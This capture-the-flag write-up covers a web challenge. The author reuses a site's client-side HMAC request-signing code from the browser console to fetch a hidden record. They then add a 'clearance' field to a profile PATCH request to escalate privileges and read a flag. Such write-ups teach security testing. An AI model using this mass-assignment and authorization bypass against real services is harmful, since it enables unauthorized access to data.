### North Pole Dispatch
---

In this challenge we are an analyst with access to an incident register.

<img src="/north_pole_dispatch/incident_register.png" alt="The incident register" width="800">
_The incident register_

Our mission is as follows:

```
At 23:41, dispatch logged a route change through retired sector NP-XX-00.
Minutes later, a copy of the incident report appeared under a workshop outside your assigned area.
The public register contains the first lead.

Follow the report trail, inspect the browser’s signed requests, 
and recover the record that was moved out of the North Pole workspace.
```

Reading through the records, we find one of interest. Finding 4211:
```
Summary:
The handoff log names missing reference 4102, but that report is absent from the North Pole register.

Analyst note:
The copy was moved outside the assigned workshop just after the NP-XX-00 route change. 
The ink smells faintly of burnt candy cane.
```

We see a reference to finding **4102**, but the finding is not present in the incident register.

Here is an example of the findings api to look at finding 4101.

<img src="/north_pole_dispatch/findings_api_example.png" alt="Findings api request in Burpsuite" width="800">
_Findings api request in Burpsuite_

We can try to change the endpoint from `/api/findings/4101` to `/api/findings/4102` but we just get one of two error message responses.

Either a signature mismatch:
```
{"error": "signature mismatch"}
```

Or if we wait too long before sending our edited request, we get a timestamp mismatch:
```
{"error": "timestamp outside accepted window"}
```

When we click a finding on the incident register webpage, there is only a single web request showing up in our HTTP history in burpsuite, and that is the call to the findings api that we just looked at. But every time we click a finding, our `Authorization` header is **different**, and it is not being set by a http response. This leads me to believe that the header has to be calculated client side, and that the signature/timestamp is part of it. It is time to open devtools and look around.

The request logic is found in `portal.8b31.js`.

```js
async function digest(value) {
  return hex(await crypto.subtle.digest('SHA-256', bytes(value)))
}
const hex = value => Array.from(new Uint8Array(value), byte => byte.toString(16).padStart(2, '0')).join('');
const encoder = new TextEncoder();
const bytes = value => encoder.encode(String(value));

async function request(url, options = {}) {
      const shape = window.__dispatchShape.make(url, options),
      meta = window.__afterHours.record(),
      jwt = window.__sessionDesk.token(),
      clock = String(Date.now() / 1000 | 0),
      bodyMark = await digest(shape.body),
      material = [
        'v2',
        shape.method,
        shape.path,
        shape.query,
        bodyMark,
        clock,
        meta.client,
        jwt
      ].join('\n'),
      algorithm = [
        'H',
        'MAC'
      ].join(''),
      key = await crypto.subtle.importKey(
        'raw',
        bytes(meta.seed),
        {
          name: algorithm,
          hash: 'SHA-256'
        },
        false,
        [
          'sign'
        ]
      ),
      proof = hex(await crypto.subtle.sign(algorithm, key, bytes(material))),
      value = [
        meta.version,
        clock,
        proof
      ].join('.') + (jwt ? `.${ jwt }` : ''),
      headers = {
        [
          meta.header
        ]: `${ meta.scheme } ${ value }`
      };
      if (navigator.webdriver === true) headers[['X-',
      'NP-',
      'Bridge'].join('')] = [
        'field',
        '-terminal'
      ].join('');
      if (shape.hasBody) headers['Content-Type'] = 'application/json';
      const response = await fetch(
        shape.target,
        {
          method: shape.method,
          headers,
          body: shape.hasBody ? shape.body : void 0
        }
      ),
      result = await response.json();
      if (!response.ok) throw Error(result.error || 'Request rejected');
      return result
    }
```

Crypto is not my expertise and I was not in a mood to make sense of any of this. Instead I looked at how the `request()` function was used in the code.

```js
async function get(url, options = {}) {
      return request(url, {
        ...options,
        method: "GET"
      })
    }
    async function post(url, body) {
      return request(url, {
        method: "POST",
        body
      })
    }
    async function patch(url, body) {
      return request(url, {
        method: "PATCH",
        body
      })
    }
```

Okay, so we just pass the url we want to request, and the options object is used to change request method and request body. Simple enough.

Now we can just paste the functions in the devtools console and call the `request()` function directly, no need to do anything fancy.

<img src="/north_pole_dispatch/request_finding_4102_console.png" alt="Requesting the missing finding from devtools console" width="800">
_Requesting the missing finding from devtools console_

In the response we can read this message, labeled internalNote:
```
Krampus says he only borrowed the route. The evidence says otherwise. The archive checks the analyst 
profile's clearance. The profile screen only submits displayName and locale, but the legacy writer 
may accept a clearance field the form never sends. Compare the profile update with the archive check, 
then try the vault again.
```

To find the profile settings, click the analysts name in the web portal.

<img src="/north_pole_dispatch/click_to_open_settings.png" alt="Click to open settings in the web portal" width="800">
_Click to open settings in the web portal_

Just like the note said, the settings contain our name and locale.

<img src="/north_pole_dispatch/settings.png" alt="Settings in the web portal" width="600">
_Settings in the web portal_

When we click to open settings, we also observe a request to `/api/profile` that responds with:

```json
{
    "displayName": "North Pole Analyst",
    "email": "analyst@northpole.test",
    "locale": "en-GB",
    "tenant": "north-pole",
    "role": "Field analyst",
    "clearance": "field"
}
```

The note also talked about "the vault", but we don't know what that is. I searched for references to vault in the source code and found this function that references the `/api/vault` endpoint.

```js
async function loadVault() {
      try {
        await get("/api/vault")
      } catch (e) {
        $("vaultMessage").textContent = e.message
      }
    }
```

Let's try to request it with the `request()` function.

<img src="/north_pole_dispatch/requesting_vault_1.png" alt="Requesting /api/vault from devtools console" width="600">
_Requesting /api/vault from devtools console_

It is now clear what we need to do. We need "dispatch" clearance to request the vault, but as we saw in the profile api response our clearance is "field". The internal notes also stated that we may be able to set our clearance.

The request generated from the web portal when we edit our settings look something like this:

```http
PATCH /api/profile HTTP/2
Host: 201.79.2.155
Authorization: Claus [...]
Content-Type: application/json
Content-Length: 53

{
    "displayName": "North Pole Analyst",
    "locale": "en-GB"
}
```

So we need to use use the `request()` function in devtools to send a `PATCH` request to `/api/profile`, and add a request body that contains a clearance field to see if we can set it to dispatch.

This is the code to do just that:
```js
body = {"displayName":"North Pole Analyst","locale":"en-GB","clearance":"dispatch"}
request("/api/profile", { method: 'PATCH', body })
```

Our clearance is now set to dispatch.

<img src="/north_pole_dispatch/setting_clearance.png" alt="Setting our clearance to dispatch in Firefox devtools" width="800">
_Setting our clearance to dispatch in Firefox devtools_

It is time to request the vault and collect the flag!

<img src="/north_pole_dispatch/flag.png" alt="Requesting /api/vault" width="800">
_Requesting /api/vault_

Flag: `O24{krampus_unsealed_the_midnight_dispatch}`